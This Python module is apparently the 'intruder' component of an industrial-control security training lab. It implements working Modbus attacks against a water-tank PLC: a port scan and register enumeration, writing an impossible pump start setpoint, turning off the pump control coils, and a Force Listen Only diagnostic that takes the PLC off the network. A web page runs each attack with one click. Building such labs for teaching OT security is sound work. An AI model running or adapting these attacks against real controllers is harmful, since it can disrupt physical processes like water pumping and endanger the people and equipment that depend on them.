"""The "intruder laptop": runs the attack scenarios against the PLC.

Two ways to use it:
  * the web page on http://localhost:8081, one button per scenario (no typing needed)
  * the command line:  python -m otlab.intruder setpoint
"""

from __future__ import annotations

import argparse
import json
import socket
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

from . import plc
from .catalog import SCENARIOS
from .modbus import DIAG_FORCE_LISTEN_ONLY, ModbusClient, ModbusError

WEB = Path(__file__).with_name("web")


def recon(target: str, port: int = 502) -> list[str]:
    ports = sorted(set(range(1, 1025)) | {port})
    log = [f"Scanning TCP ports 1-1024 on {target} ..."]
    open_ports = []
    for p in ports:
        try:
            with socket.create_connection((target, p), timeout=0.2):
                open_ports.append(p)
        except OSError:
            pass
    log.append(f"Open ports: {', '.join(map(str, open_ports)) or 'none'}")
    if port not in open_ports:
        log.append(f"Port {port} is closed, stopping here.")
        return log
    with ModbusClient(target, port) as mb:
        ident = mb.read_device_identification()
        log.append("Device identification: " + "; ".join(ident.values()))
        log.append(f"Coils 0-15:             {[int(b) for b in mb.read_coils(0, 16)]}")
        log.append(f"Discrete inputs 0-15:   {[int(b) for b in mb.read_discrete_inputs(0, 16)]}")
        holding = mb.read_holding_registers(0, 16)
        log.append(f"Holding registers 0-15: {holding}")
        log.append(f"Input registers 0-15:   {mb.read_input_registers(0, 16)}")
    log.append(
        f"Holding registers 0 and 1 hold {holding[0]} and {holding[1]}, and input register 0 moves between them: "
        "they look like the pump start and stop levels."
    )
    return log


def setpoint(target: str, port: int = 502) -> list[str]:
    with ModbusClient(target, port) as mb:
        before = mb.read_holding_registers(plc.HR_START_LEVEL, 1)[0]
        mb.write_register(plc.HR_START_LEVEL, 1200)
        after = mb.read_holding_registers(plc.HR_START_LEVEL, 1)[0]
    return [
        f"Pump start level was {before / 10:.0f} %.",
        "Wrote 1200 to holding register 0 (Write Single Register, function 6).",
        f"Pump start level is now {after / 10:.0f} %, higher than the tank can fill. The pump will not start again. Watch the tank on the HMI.",
    ]


def pump_stop(target: str, port: int = 502) -> list[str]:
    with ModbusClient(target, port) as mb:
        mb.write_coil(plc.COIL_AUTO, False)
        mb.write_coil(plc.COIL_MANUAL_PUMP, False)
        auto, manual = mb.read_coils(0, 2)
    return [
        "Wrote OFF to coil 0, automatic mode (Write Single Coil, function 5).",
        "Wrote OFF to coil 1, manual pump command (Write Single Coil, function 5).",
        f"Automatic mode is now {'ON' if auto else 'OFF'} and the pump command is {'ON' if manual else 'OFF'}. Watch the tank on the HMI.",
    ]


def listen_only(target: str, port: int = 502) -> list[str]:
    with ModbusClient(target, port) as mb:
        mb.diagnostics(DIAG_FORCE_LISTEN_ONLY, expect_reply=False)
        time.sleep(0.5)
    try:
        with ModbusClient(target, port, timeout=2) as mb:
            mb.read_input_registers(0, 1)
        answer = "The PLC still answers."
    except (TimeoutError, OSError, ModbusError):
        answer = "The PLC no longer answers. The HMI has lost its view of the tank."
    return [
        "Sent Diagnostics sub-function 4, Force Listen Only Mode (function 8). The standard says this request gets no reply.",
        answer,
    ]


RUNNERS = {"recon": recon, "setpoint": setpoint, "pump-stop": pump_stop, "listen-only": listen_only}


def run_scenario(name: str, target: str, port: int = 502) -> list[str]:
    try:
        return RUNNERS[name](target, port)
    except (OSError, ModbusError) as exc:
        return [f"Could not finish: {exc}"]


class _Handler(BaseHTTPRequestHandler):
    server_version = "intruder"

    def log_message(self, fmt, *args):  # keep the container log readable
        pass

    def _send(self, code: int, body: bytes, ctype: str) -> None:
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        path = self.path.split("?")[0]
        if path in ("/", "/index.html"):
            self._send(200, (WEB / "intruder.html").read_bytes(), "text/html; charset=utf-8")
        elif path == "/api/scenarios":
            data = [{k: s[k] for k in ("id", "number", "title", "title_ar", "what", "what_ar", "attack")} for s in SCENARIOS]
            self._send(200, json.dumps(data).encode(), "application/json")
        elif path == "/healthz":
            self._send(200, b"ok", "text/plain")
        else:
            self._send(404, b"not found", "text/plain")

    def do_POST(self):
        name = self.path.removeprefix("/api/run/")
        if name not in RUNNERS:
            self._send(404, b"unknown scenario", "text/plain")
            return
        with self.server.lock:  # type: ignore[attr-defined]  # one scenario at a time
            started = time.time()
            log = run_scenario(name, self.server.target, self.server.port)  # type: ignore[attr-defined]
        print(f"{time.strftime('%H:%M:%S')} intruder ran {name}: {log[-1]}", flush=True)
        self._send(200, json.dumps({"scenario": name, "started": started, "log": log}).encode(), "application/json")


def serve(target: str, port: int, listen: str, web_port: int) -> None:
    httpd = ThreadingHTTPServer((listen, web_port), _Handler)
    httpd.target, httpd.port, httpd.lock = target, port, threading.Lock()  # type: ignore[attr-defined]
    print(f"intruder page on http://{listen}:{web_port} (target PLC {target}:{port})", flush=True)
    httpd.serve_forever()


def main(argv: list[str] | None = None) -> None:
    parser = argparse.ArgumentParser(description="Run the lab's attack scenarios against the PLC")
    parser.add_argument("scenario", choices=[*RUNNERS, "all", "serve"], help="scenario to run, or 'serve' for the web page")
    parser.add_argument("--target", default="10.77.0.10")
    parser.add_argument("--port", type=int, default=502)
    parser.add_argument("--web-port", type=int, default=8081)
    parser.add_argument("--listen", default="0.0.0.0")
    args = parser.parse_args(argv)
    if args.scenario == "serve":
        serve(args.target, args.port, args.listen, args.web_port)
        return
    for name in RUNNERS if args.scenario == "all" else [args.scenario]:
        print(f"== {name}")
        for line in run_scenario(name, args.target, args.port):
            print("  " + line)


if __name__ == "__main__":
    main()
